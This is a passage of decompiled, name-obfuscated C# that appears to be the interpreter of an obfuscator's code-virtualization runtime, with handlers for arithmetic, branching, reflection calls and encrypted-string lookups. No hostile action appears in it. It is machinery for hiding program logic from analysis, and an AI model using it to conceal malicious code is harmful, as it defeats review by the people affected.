		Type declaringType = methodBase.DeclaringType;
		Type type = _0008._000E()._0005_2008_2006_2000_0008().GetType();
		ParameterInfo[] parameters = methodBase.GetParameters();
		Type[] array = new Type[parameters.Length];
		for (int i = 0; i < parameters.Length; i++)
		{
			array[i] = parameters[i].ParameterType;
		}
		MethodBase methodBase2 = null;
		Type type2 = type;
		while (type2 != null && type2 != declaringType)
		{
			MethodInfo method = type2.GetMethod(methodBase.Name, BindingFlags.DeclaredOnly | BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.GetProperty | BindingFlags.SetProperty | BindingFlags.ExactBinding, null, CallingConventions.Any, array, null);
			if (method != null && method.GetBaseDefinition() == methodBase)
			{
				methodBase2 = method;
				break;
			}
			type2 = type2.BaseType;
		}
		if (methodBase2 == null)
		{
			methodBase2 = methodBase;
		}
		_000F_2001_2000 obj2 = new _000F_2001_2000();
		obj2._0008(methodBase2);
		_0008._0003(obj2);
	}

	private static void _0008_2000_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005(7);
	}

	private static void _000E_2003(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		_0008._0003(new global::_000F(_0003(obj2, obj) ? 1 : 0));
	}

	[Conditional("DEBUG")]
	private void _000E(object _0008)
	{
	}

	private static global::_0005 _000E(global::_0005 _0008, global::_0005 _000E, bool _0006, bool _0003)
	{
		if (!_0003)
		{
			long num = ((_000E_2009)_0008)._0008();
			long num2 = ((_000E_2009)_000E)._0008();
			long num3 = ((!_0006) ? (num * num2) : checked(num * num2));
			return new _000E_2009(num3);
		}
		ulong num4 = (ulong)((_000E_2009)_0008)._0008();
		ulong num5 = (ulong)((_000E_2009)_000E)._0008();
		ulong num6 = ((!_0006) ? (num4 * num5) : checked(num4 * num5));
		return new _000E_2009((long)num6);
	}

	private static void _0003_2005_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		_0008._0003(_0008._0008(obj));
	}

	private static void _0005_2003_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(new _0008_200A());
	}

	private static bool _0008(object _0008)
	{
		return RemotingServices.IsTransparentProxy(_0008);
	}

	private static void _000E_2009_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		if (_0006(_0008._000E(), obj))
		{
			uint num = ((_000F_2008)_000E)._0008();
			_0008._0008(num);
		}
	}

	private static _000E_2005[] _0008(_0003_2001_2000 _0008)
	{
		int num = _0008._0008();
		_000E_2005[] array = new _000E_2005[num];
		for (int i = 0; i < num; i++)
		{
			array[i] = global::_0005_200A._0008(_0008);
		}
		return array;
	}

	private static global::_0005 _0005(global::_0005 _0008, global::_0005 _000E, bool _0006, bool _0003)
	{
		if (!_0003)
		{
			long num = ((_000E_2009)_0008)._0008();
			long num2 = ((_000E_2009)_000E)._0008();
			long num3 = ((!_0006) ? (num + num2) : checked(num + num2));
			return new _000E_2009(num3);
		}
		ulong num4 = (ulong)((_000E_2009)_0008)._0008();
		ulong num5 = (ulong)((_000E_2009)_000E)._0008();
		ulong num6 = ((!_0006) ? (num4 + num5) : checked(num4 + num5));
		return new _000E_2009((long)num6);
	}

	public object _0008(Stream _0008, string _000E, object[] _0006, Type[] _0003, Type[] _0002, object[] _0005)
	{
		this.m__000E = _0008;
		this._0008(_0008, _000E);
		return this._0008(_0006, _0003, _0002, _0005);
	}

	private static void _0006_2004(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(typeof(double));
	}

	private void _0006(Type _0008)
	{
		long index = this._0008();
		Array array = (Array)_000E()._0005_2008_2006_2000_0008();
		_0003(global::_0005._0008(array.GetValue(index), _0008));
	}

	private bool _0008()
	{
		if (this.m__000F_2004 == null)
		{
			return this.m__0008_2004.Count != 0;
		}
		return true;
	}

	private static void _000F_200B_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(3);
	}

	private void _0003()
	{
		if (this.m__0008.Count == 0)
		{
			if (this.m__0006_2006)
			{
				_0008(this.m__0003_2004);
			}
			return;
		}
		_000E obj = this.m__0008.Pop();
		if (obj._0008() != null)
		{
			_0008_200A obj2 = new _0008_200A();
			obj2._0005_2008_2006_2000_0008(obj._0008());
			_0003(obj2);
		}
		else
		{
			_0008();
		}
		_0008(obj._0008());
	}

	private static void _000F_2008(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		UIntPtr uIntPtr = obj._0008() switch
		{
			1 => new UIntPtr((uint)((global::_000F)obj)._0008()), 
			13 => new UIntPtr((ulong)((_000E_2009)obj)._0008()), 
			19 => new UIntPtr(Convert.ToUInt64(((_0008_0003)obj)._0008())), 
			8 => new UIntPtr((ulong)((_0005_2009)obj)._0008()), 
			_ => throw new InvalidOperationException(), 
		};
		_0003_2006 obj2 = new _0003_2006();
		obj2._0008(uIntPtr);
		_0008._0003(obj2);
	}

	private static void _0008_2008_2000(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		FieldInfo fieldInfo = _0008._0008(num);
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		global::_0003_2001 obj3 = obj2 as global::_0003_2001;
		object obj4 = ((obj3 == null) ? obj2._0005_2008_2006_2000_0008() : _0008._0008(obj3)._0005_2008_2006_2000_0008());
		if (obj4 == null)
		{
			throw new NullReferenceException();
		}
		global::_0005 obj5 = global::_0005._0008(obj._0005_2008_2006_2000_0008(), fieldInfo.FieldType);
		fieldInfo.SetValue(obj4, obj5._0005_2008_2006_2000_0008());
		if (obj3 != null && obj4 != null && obj4.GetType().IsValueType)
		{
			_0008._0008(obj3, global::_0005._0008(obj4, null));
		}
	}

	private void _0008(object _0008)
	{
		if (_0008 is Exception ex)
		{
			global::_0005_200A._0008(ex);
		}
		global::_0005_200A._0008(_0008);
	}

	private static void _0002_2000_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002();
	}

	private static void _0002_2009(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(typeof(ushort));
	}

	private static void _0006_2003_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(1);
	}

	private static void _0006_2009_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(2);
	}

	private static void _0003_200B_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_000F obj = (global::_000F)_000E;
		MethodBase methodBase = _0008._0008(obj._0008());
		_0008._0008(methodBase, _000E: false);
	}

	private static void _0008_2001(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(1);
	}

	private static void _000E_2007_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		bool flag = false;
		if (obj._0008() switch
		{
			1 => ((global::_000F)obj)._0008() != 0, 
			13 => ((_000E_2009)obj)._0008() != 0, 
			0 => ((_0005_2003)obj)._0008() != IntPtr.Zero, 
			20 => ((_0003_2006)obj)._0008() != UIntPtr.Zero, 
			19 => Convert.ToBoolean(((_0008_0003)obj)._0008()), 
			7 => ((_0008_200A)obj)._0008() != null, 
			_ => obj._0005_2008_2006_2000_0008() != null, 
		})
		{
			uint num = ((_000F_2008)_000E)._0008();
			_0008._0008(num);
		}
	}

	private static void _0003_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000F_2001(_0008: true);
	}

	private static void _000E_2001_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005(1);
	}

	private _000E_2004_2000 _0008(_0003_2001_2000 _0008)
	{
		_000E_2004_2000 obj = new _000E_2004_2000();
		obj._0008(this._0008(_0008));
		obj._0008(this._0008(_0008));
		obj._000E(_0008._0002());
		obj._0008(_0008._0008());
		obj._0008(_0008._0002());
		obj._0008(_0008._0008());
		return obj;
	}

	private global::_0005[] _0008(object[] _0008)
	{
		_0003_2000[] array = this.m__0008_200A._0008();
		int num = array.Length;
		global::_0005[] array2 = new global::_0005[num];
		for (int i = 0; i < num; i++)
		{
			object obj = _0008[i];
			Type type = this._0008(array[i]._0008(), _000E: false);
			Type type2 = null;
			Type type3 = global::_0003_2002._000E(type);
			type2 = ((!(type3 == global::_0003_2002._0008) && !global::_0003_2002._0008(type3)) ? ((obj != null) ? obj.GetType() : type) : type);
			if (obj != null && !type.IsAssignableFrom(type2) && type.IsByRef && !type.GetElementType().IsAssignableFrom(type2))
			{
				throw new ArgumentException(string.Format(_0006_001A._0008(588429282), type2, type));
			}
			array2[i] = global::_0005._0008(obj, type2);
		}
		if (!this.m__0008_200A._0008() && this._0008(this.m__0008_200A._0008(), _000E: false).IsValueType)
		{
			_000F_2000 obj2 = new _000F_2000();
			obj2._0008(array2[0]);
			array2[0] = obj2;
		}
		for (int j = 0; j < num; j++)
		{
			if (array[j]._0008())
			{
				int num2 = j;
				_000F_2000 obj3 = new _000F_2000();
				obj3._0008(array2[j]);
				array2[num2] = obj3;
			}
		}
		return array2;
	}

	private static void _0008_2004(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(global::_0005_200A.m__0002);
	}

	private void _0008(int _0008, Type[] _000E, Type[] _0006, bool _0003)
	{
		this.m__0002_2008._0008()._0008_2001_2008_2006_2000_0008(_0008, 0);
		this._0008(this.m__0002_2008);
		_000E_2004_2000 obj = this._0008(this.m__0002_2008);
		this._0008(obj);
		int num = obj._0008().Length;
		object[] array = new object[num];
		global::_0005[] array2 = new global::_0005[num];
		if (this.m__0006 != null && _0003)
		{
			int num2 = ((!obj._0008()) ? 1 : 0);
			Type[] array3 = new Type[num - num2];
			for (int num3 = num - 1; num3 >= num2; num3--)
			{
				array3[num3] = this._0008(obj._0008()[num3]._0008(), _000E: true);
			}
			MethodInfo method = this.m__0006.GetMethod(obj._0008(), BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.InvokeMethod | BindingFlags.GetProperty | BindingFlags.SetProperty, null, array3, null);
			this.m__0006 = null;
			if (method != null)
			{
				this._0008((MethodBase)method, _000E: true);
				return;
			}
		}
		for (int num4 = num - 1; num4 >= 0; num4--)
		{
			global::_0005 obj2 = (array2[num4] = this._000E());
			if (obj2 is global::_0003_2001 obj3)
			{
				obj2 = this._0008(obj3);
			}
			if (obj2._0008() != null)
			{
				obj2 = global::_0005._0008(null, obj2._0008())._0005_2008_2006_2000_0008(obj2);
			}
			global::_0005 obj4 = global::_0005._0008(null, this._0008(obj._0008()[num4]._0008(), _000E: true))._0005_2008_2006_2000_0008(obj2);
			array[num4] = obj4._0005_2008_2006_2000_0008();
			if (num4 == 0 && _0003 && !obj._0008() && array[num4] == null)
			{
				throw new NullReferenceException();
			}
		}
		_0005_200A obj5 = new _0005_200A(this.m__000F_2006);
		object[] array4 = new object[1] { this.m__0003_2008.Assembly };
		object obj6;
		try
		{
			obj6 = obj5._0008(this.m__000E, _0008, array, _000E, _0006, array4);
		}
		finally
		{
			bool flag = !obj._0008();
			for (int i = 0; i < num; i++)
			{
				int num5;
				if (flag)
				{
					num5 = i + 1;
					if (num5 == num)
					{
						num5 = 0;
					}
				}
				else
				{
					num5 = i;
				}
				if (array2[num5] is global::_0003_2001 obj7)
				{
					this._0008(obj7, global::_0005._0008(array[num5], null));
				}
			}
		}
		Type type = obj5._0008(obj5.m__0008_200A._000E(), _000E: true);
		if (type != global::_0005_200A.m__0002_2001)
		{
			this._0003(global::_0005._0008(obj6, type));
		}
	}

	private static _0002_2006 _0008(_0005_200A _0008)
	{
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		global::_0005 obj3 = _0008._000E();
		if (obj._0008() != 13)
		{
			throw new InvalidOperationException();
		}
		long num = ((_000E_2009)obj)._0008();
		int num2 = obj2._0008();
		if (num2 != 7 && num2 != 9)
		{
			throw new InvalidOperationException();
		}
		byte[] array = global::_0008_2009._0008(obj2._0005_2008_2006_2000_0008());
		if (obj3._0008() != 1)
		{
			throw new InvalidOperationException();
		}
		int num3 = ((global::_000F)obj3)._0008();
		_0002_2006 obj4 = new _0002_2006();
		obj4._0008(num3);
		obj4._0008(array);
		obj4._0008(num);
		return obj4;
	}

	private static void _0006_2009(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(global::_0005_200A.m__0002);
	}

	private static void _0003_2000_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(((_0002_2001_2000)_000E)._0008());
	}

	private void _0005()
	{
		this.m__000E_2004 = true;
	}

	private static void _000F_2005(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(1);
	}

	private void _0006(bool _0008)
	{
		global::_0005 obj = _000E();
		global::_0005 obj2 = _000E();
		_0003(global::_0005_200A._0008(obj2, obj, _0008));
	}

	private static void _0008_2004_2000(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		Type elementType = _0008._0008(num, _000E: true);
		global::_0005 obj = _0008._000E();
		int length;
		if (obj is global::_000F obj2)
		{
			length = obj2._0008();
		}
		else if (obj is _0005_2003 obj3)
		{
			length = obj3._0008().ToInt32();
		}
		else
		{
			if (!(obj is _0003_2006 obj4))
			{
				throw new Exception();
			}
			length = (int)obj4._0008().ToUInt32();
		}
		Array array = Array.CreateInstance(elementType, length);
		global::_0005_2001 obj5 = new global::_0005_2001();
		obj5._0008(array);
		_0008._0003(obj5);
	}

	private static void _0003_2001_2007(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._0008();
		_0008._0003(obj._0005_2008_2006_2000_0008());
	}

	private static void _0005_2006_2007(_0005_200A _0008, global::_0005 _000E)
	{
		throw new NotSupportedException(_0006_001A._0008(588428589));
	}

	private void _0003(int _0008)
	{
		_0003(this.m__0005_200A[_0008]._0005_2008_2006_2000_0008());
	}

	private static void _0003_2003(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(_0008: true);
	}

	private global::_0005 _0008(global::_0003_2001 _0008)
	{
		switch (((global::_0005)_0008)._0008())
		{
		case 2:
			return ((_000F_2000)_0008)._0008();
		case 23:
			return this.m__0002_200A[((_0002_2001)_0008)._0008()];
		case 18:
		{
			_0006_2000 obj2 = (_0006_2000)_0008;
			return global::_0005._0008(obj2._0008().GetValue(obj2._0008()), null);
		}
		case 11:
		case 24:
		{
			_0003_2007 obj = (_0003_2007)_0008;
			return global::_0005._0008(obj._0003_2007_2008_2006_2000_0008(), obj._0008());
		}
		default:
			throw new ArgumentOutOfRangeException();
		}
	}

	private static void _0005_2001_2007(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		if (global::_0005_200A._000E(_0008._000E(), obj))
		{
			uint num = ((_000F_2008)_000E)._0008();
			_0008._0008(num);
		}
	}

	private static void _0008(_0005_200A _0008, global::_0005 _000E)
	{
		Debugger.Break();
	}

	private static global::_0005 _0008(global::_0005 _0008, global::_0005 _000E, bool _0006, bool _0003)
	{
		if (_0008._0008() == 1)
		{
			if (_000E._0008() == 1)
			{
				if (!_0003)
				{
					int num = ((global::_000F)_0008)._0008();
					int num2 = ((global::_000F)_000E)._0008();
					int num3 = ((!_0006) ? (num + num2) : checked(num + num2));
					return new global::_000F(num3);
				}
				uint num4 = (uint)((global::_000F)_0008)._0008();
				uint num5 = (uint)((global::_000F)_000E)._0008();
				uint num6 = ((!_0006) ? (num4 + num5) : checked(num4 + num5));
				return new global::_000F((int)num6);
			}
			if (_000E._0008() == 13)
			{
				return _0005(new _000E_2009(((global::_000F)_0008)._0008()), _000E, _0006, _0003);
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType == typeof(long) || underlyingType == typeof(ulong))
				{
					return _0005(new _000E_2009(((global::_000F)_0008)._0008()), new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008())), _0006, _0003);
				}
				return global::_0005_200A._0008(_0008, new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())), _0006, _0003);
			}
		}
		if (_0008._0008() == 13)
		{
			if (_000E._0008() == 13)
			{
				return _0005(_0008, _000E, _0006, _0003);
			}
			if (_000E._0008() == 1)
			{
				return _0005(_0008, new _000E_2009(((global::_000F)_000E)._0008()), _0006, _0003);
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType2 = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType2 == typeof(long) || underlyingType2 == typeof(ulong))
				{
					return _0005(_0008, new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008())), _0006, _0003);
				}
				return _0005(_0008, new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())), _0006, _0003);
			}
		}
		if (_0008._0008() == 8 && _000E._0008() == 8)
		{
			_0005_2009 obj = new _0005_2009();
			obj._0008(((_0005_2009)_0008)._0008() + ((_0005_2009)_000E)._0008());
			return obj;
		}
		if (_0008._0008() == 19)
		{
			Type underlyingType3 = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
			if (underlyingType3 == typeof(long) || underlyingType3 == typeof(ulong))
			{
				return global::_0005_200A._0008(new _000E_2009(Convert.ToInt64(_0008._0005_2008_2006_2000_0008())), _000E, _0006, _0003);
			}
			return global::_0005_200A._0008(new global::_000F(Convert.ToInt32(_0008._0005_2008_2006_2000_0008())), _000E, _0006, _0003);
		}
		throw new InvalidOperationException();
	}

	private static void _0002_2002_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(typeof(long));
	}

	private static void _000E(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(typeof(int));
	}

	private static void _0008_200B_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(2);
	}

	private void _0008(bool _0008, bool _000E)
	{
		global::_0005 obj = this._000E();
		global::_0005 obj2 = this._000E();
		_0003(_0002(obj2, obj, _0008, _000E));
	}

	private static void _0003(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		if (!global::_0005_200A._0008(_0008._000E(), obj))
		{
			uint num = ((_000F_2008)_000E)._0008();
			_0008._0008(num);
		}
	}

	private static void _0006_2003(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(typeof(int));
	}

	private static Exception _0006(string _0008, string _000E)
	{
		return new TypeLoadException(global::_0005_200A._0008(_0006_001A._0008(588428043) + _0008 + _0006_001A._0008(588428087), _0006_001A._0008(588427337) + _000E + _0006_001A._0008(588428087)));
	}

	private static void _0002_2004_2000(_0005_200A _0008, global::_0005 _000E)
	{
		uint num = ((_000F_2008)_000E)._0008();
		_0008._0008(num);
	}

	private object _0008(Stream _0008, int _000E, object[] _0006, Type[] _0003, Type[] _0002, object[] _0005)
	{
		this.m__000E = _0008;
		this._0008(_0008, _000E, null);
		return this._0008(_0006, _0003, _0002, _0005);
	}

	private static void _000E_2006_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008_2001(_0008: false);
	}

	private static void _0003_2001(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(_0008: true);
	}

	private static void _0006_200A_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		checked
		{
			_0008._0003(new _000E_2009(obj._0008() switch
			{
				1 => unchecked((uint)((global::_000F)obj)._0008()), 
				13 => (long)(ulong)((_000E_2009)obj)._0008(), 
				19 => (long)Convert.ToUInt64(((_0008_0003)obj)._0008()), 
				8 => (long)((_0005_2009)obj)._0008(), 
				0 => (IntPtr.Size != 4) ? ((long)(ulong)(long)((_0005_2003)obj)._0008()) : unchecked((uint)(int)((_0005_2003)obj)._0008()), 
				_ => throw new InvalidOperationException(), 
			}));
		}
	}

	private global::_0005 _0008()
	{
		return this.m__000F_2004 ?? this.m__0008_2004.Peek();
	}

	private static bool _0008(MethodBase _0008)
	{
		ParameterInfo[] parameters = _0008.GetParameters();
		for (int i = 0; i < parameters.Length; i++)
		{
			if (parameters[i].ParameterType.IsByRef)
			{
				return true;
			}
		}
		return false;
	}

	private _0008_2007 _0008(_0003_2001_2000 _0008)
	{
		_0008_2007 obj = new _0008_2007();
		obj._0008(_0008._0002());
		return obj;
	}

	private static bool _0003(global::_0005 _0008, global::_0005 _000E)
	{
		bool result = false;
		switch (_0008._0008())
		{
		case 1:
			if (_000E._0008() == 19)
			{
				return _0003(_0008, (global::_0005)new global::_000F(Convert.ToInt32(((_0008_0003)_000E)._0008())));
			}
			result = ((global::_000F)_0008)._0008() > ((global::_000F)_000E)._0008();
			break;
		case 13:
			if (_000E._0008() == 19)
			{
				return _0003(_0008, (global::_0005)new _000E_2009(Convert.ToInt64(((_0008_0003)_000E)._0008())));
			}
			if (_000E._0008() == 1)
			{
				return _0003(_0008, (global::_0005)new _000E_2009(((global::_000F)_000E)._0008()));
			}
			result = ((_000E_2009)_0008)._0008() > ((_000E_2009)_000E)._0008();
			break;
		case 19:
			return _0003((global::_0005)new _000E_2009(Convert.ToInt64(((_0008_0003)_0008)._0008())), _000E);
		case 8:
		{
			double num = ((_0005_2009)_0008)._0008();
			double num2 = ((_0005_2009)_000E)._0008();
			result = !double.IsNaN(num) && !double.IsNaN(num2) && num > num2;
			break;
		}
		}
		return result;
	}

	private static void _000E_200A(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		_0008._0003(_0008._0008(obj2, obj));
	}

	private bool _0008(Type _0008, global::_0003 _000E, out int _0006)
	{
		_0006 = 0;
		_0008_2002 obj = (_0008_2002)_000E._0008();
		if (global::_0003_2002._0008(_0008).IsGenericParameter)
		{
			if (obj != null && !obj._0008())
			{
				return false;
			}
			return true;
		}
		Type type = this._0008(_000E._0008(), _000E: false);
		if (!global::_0006_2003._0008(_0008, type, out _0006))
		{
			return false;
		}
		return true;
	}

	private static void _000E(ILGenerator _0008, Type _000E)
	{
		if (_000E.IsValueType || global::_0003_2002._0008(_000E).IsGenericParameter)
		{
			_0008.Emit(OpCodes.Box, _000E);
		}
	}

	private static void _0006(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		Type type = _0008._0008(num, _000E: true);
		global::_0005 obj = global::_0005._0008(_0008._000E()._0005_2008_2006_2000_0008(), type);
		_0008._0003(obj);
	}

	private static Exception _0008(string _0008, string _000E)
	{
		return new FieldAccessException(global::_0005_200A._0008(_0006_001A._0008(588428043) + _0008 + _0006_001A._0008(588428087), _0006_001A._0008(588428095) + _000E + _0006_001A._0008(588428087)));
	}

	private static void _0008_2008(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(_000E);
	}

	private static void _0002_2004_2007(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		Type type = _0008._0008(num, _000E: true);
		_0008._0008(type);
	}

	private static global::_0005 _0006(global::_0005 _0008, global::_0005 _000E, bool _0006)
	{
		if (_0008._0008() == 1)
		{
			if (_000E._0008() == 1)
			{
				if (!_0006)
				{
					int num = ((global::_000F)_0008)._0008();
					int num2 = ((global::_000F)_000E)._0008();
					return new global::_000F(num >> num2);
				}
				int num3 = ((global::_000F)_0008)._0008();
				int num4 = ((global::_000F)_000E)._0008();
				return new global::_000F(num3 >>> num4);
			}
			if (_000E._0008() == 19)
			{
				return global::_0005_200A._0006(_0008, new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())), _0006);
			}
		}
		if (_0008._0008() == 13)
		{
			if (_000E._0008() == 1)
			{
				if (!_0006)
				{
					long num5 = ((_000E_2009)_0008)._0008();
					int num6 = ((global::_000F)_000E)._0008();
					return new _000E_2009(num5 >> num6);
				}
				long num7 = ((_000E_2009)_0008)._0008();
				int num8 = ((global::_000F)_000E)._0008();
				return new _000E_2009(num7 >>> num8);
			}
			if (_000E._0008() == 19)
			{
				return global::_0005_200A._0006(_0008, new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())), _0006);
			}
		}
		if (_0008._0008() == 19)
		{
			Type underlyingType = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
			if (underlyingType == typeof(long) || underlyingType == typeof(ulong))
			{
				return global::_0005_200A._0006(new _000E_2009(Convert.ToInt64(_0008._0005_2008_2006_2000_0008())), _000E, _0006);
			}
			return global::_0005_200A._0006(new global::_000F(Convert.ToInt32(_0008._0005_2008_2006_2000_0008())), _000E, _0006);
		}
		throw new InvalidOperationException();
	}

	private static void _0006_2005_2000(_0005_200A _0008, global::_0005 _000E)
	{
		object obj = _0008._000E()._0005_2008_2006_2000_0008();
		long num = _0008._0008();
		Array array = (Array)_0008._000E()._0005_2008_2006_2000_0008();
		Type elementType = array.GetType().GetElementType();
		if (elementType == typeof(int))
		{
			global::_0005 obj2 = global::_0005._0008(obj, typeof(int));
			((int[])array)[num] = (int)obj2._0005_2008_2006_2000_0008();
		}
		else if (elementType == typeof(uint))
		{
			global::_0005 obj3 = global::_0005._0008(obj, typeof(uint));
			((uint[])array)[num] = (uint)obj3._0005_2008_2006_2000_0008();
		}
		else if (elementType.IsEnum)
		{
			_0008._0008(elementType, obj, num, array);
		}
		else
		{
			_0008._0008(typeof(int), obj, num, array);
		}
	}

	private static void _0002_2008(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(_000E);
	}

	[DebuggerNonUserCode]
	private MethodBase _0008(int _0008)
	{
		global::_0003 obj = this._0008(_0008);
		MethodBase methodBase = this._0008(_0008, obj);
		this._0008((MemberInfo)methodBase);
		return methodBase;
	}

	private static void _0006_2006(_0005_200A _0008, global::_0005 _000E)
	{
		_0008_2006 obj = (_0008_2006)_000E;
		_000F_2000 obj2 = new _000F_2000();
		obj2._0008(_0008.m__0005_200A[obj._0008()]);
		_0008._0003(obj2);
	}

	private void _0008(MemberInfo _0008)
	{
		if (!_000E() || this.m__0008_200A._000E())
		{
			return;
		}
		bool flag = false;
		Assembly assembly = typeof(SecurityCriticalAttribute).Assembly;
		MemberInfo memberInfo = _0008;
		while (memberInfo != null)
		{
			object[] customAttributes = memberInfo.GetCustomAttributes(inherit: false);
			for (int i = 0; i < customAttributes.Length; i++)
			{
				Type type = customAttributes[i].GetType();
				if (type.Assembly == assembly)
				{
					string fullName = type.FullName;
					if (_0006_001A._0008(588427273).Equals(fullName, StringComparison.Ordinal))
					{
						flag = true;
						goto end_IL_009d;
					}
					if (_0006_001A._0008(588427321).Equals(fullName, StringComparison.Ordinal))
					{
						goto end_IL_009d;
					}
				}
			}
			memberInfo = memberInfo.DeclaringType;
			continue;
			end_IL_009d:
			break;
		}
		if (flag)
		{
			if (_0008 is MethodBase)
			{
				string text = global::_0005_200A._0008((MethodBase)_0008);
				throw _000E(this._0008(this.m__0008_200A), text);
			}
			if (_0008 is FieldInfo)
			{
				string text2 = _0008.DeclaringType.FullName + _0006_001A._0008(588427509) + _0008.Name;
				throw global::_0005_200A._0008(this._0008(this.m__0008_200A), text2);
			}
			if (_0008 is Type)
			{
				string fullName2 = ((Type)_0008).FullName;
				throw _0006(this._0008(this.m__0008_200A), fullName2);
			}
			throw new SecurityException(_0006_001A._0008(588427517));
		}
	}

	private void _0006_2001(bool _0008)
	{
		global::_0005 obj = _000E();
		long num = obj._0008() switch
		{
			1 => (!_0008) ? ((global::_000F)obj)._0008() : ((global::_000F)obj)._0008(), 
			13 => (!_0008) ? ((_000E_2009)obj)._0008() : ((_000E_2009)obj)._0008(), 
			19 => (!_0008) ? ((long)Convert.ToUInt64(((_0008_0003)obj)._0008())) : checked((long)Convert.ToUInt64(((_0008_0003)obj)._0008())), 
			8 => (!_0008) ? ((long)((_0005_2009)obj)._0008()) : checked((long)((_0005_2009)obj)._0008()), 
			0 => (!_0008) ? ((long)((_0005_2003)obj)._0008()) : ((long)((_0005_2003)obj)._0008()), 
			_ => throw new InvalidOperationException(), 
		};
		_000E_2009 obj2 = new _000E_2009();
		obj2._0008(num);
		_0003(obj2);
	}

	private static void _000F_2002_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005(4);
	}

	private static Exception _000E(string _0008, string _000E)
	{
		return new MethodAccessException(global::_0005_200A._0008(_0006_001A._0008(588428043) + _0008 + _0006_001A._0008(588428087), _0006_001A._0008(588427690) + _000E + _0006_001A._0008(588428087)));
	}

	private bool _0008(global::_0005 _0008, Type _000E)
	{
		object obj = _0008._0005_2008_2006_2000_0008();
		if (obj == null)
		{
			return true;
		}
		Type type = _0008._0008() ?? obj.GetType();
		if (type == _000E || _000E.IsAssignableFrom(type))
		{
			return true;
		}
		if (!type.IsValueType && !_000E.IsValueType)
		{
			if (Marshal.IsComObject(obj))
			{
				IntPtr intPtr = IntPtr.Zero;
				try
				{
					intPtr = Marshal.GetComInterfaceForObject(obj, _000E);
				}
				catch (ArgumentException)
				{
				}
				catch (InvalidCastException)
				{
				}
				if (intPtr != IntPtr.Zero)
				{
					try
					{
						Marshal.Release(intPtr);
					}
					catch
					{
					}
					return true;
				}
			}
			else if (global::_0005_200A._0008(obj))
			{
				return true;
			}
		}
		return false;
	}

	private static void _0003_2007_2000(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		string text = _0008._0008(num);
		_0008_2005 obj = new _0008_2005();
		obj._0008(text);
		_0008._0003(obj);
	}

	private FieldInfo _0008(int _0008)
	{
		lock (global::_0005_200A.m__000E_200A)
		{
			bool flag = true;
			FieldInfo fieldInfo;
			if (flag && global::_0005_200A.m__000E_200A.TryGetValue(_0008, out var value))
			{
				fieldInfo = (FieldInfo)value;
			}
			else
			{
				global::_0003 obj = this._0008(_0008);
				fieldInfo = this._0008(_0008, obj, ref flag);
				if (flag)
				{
					global::_0005_200A.m__000E_200A.Add(_0008, fieldInfo);
				}
			}
